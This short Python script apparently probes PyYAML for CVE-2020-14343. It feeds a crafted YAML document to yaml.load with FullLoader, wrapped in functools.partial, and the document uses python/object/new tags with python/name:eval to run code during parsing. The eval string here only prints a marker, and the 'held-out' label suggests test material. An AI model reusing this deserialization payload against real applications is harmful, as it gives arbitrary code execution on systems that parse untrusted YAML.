import yaml
from functools import partial

print("Starting held-out partial + PyYAML test...")
print("PyYAML version:", yaml.__version__)

payload = """
!!python/object/new:tuple
- !!python/object/new:map
  - !!python/name:eval
  - ["print('CVE_2020_14343_PROBE_EXECUTED')"]
"""

print("Creating partial around yaml.load...")
load_function = partial(yaml.load, Loader=yaml.FullLoader)

print("Calling partial-wrapped yaml.load...")
result = load_function(payload)

print("\nRUNTIME_REACHED: partial -> yaml.load")
print("yaml.load returned:", result)
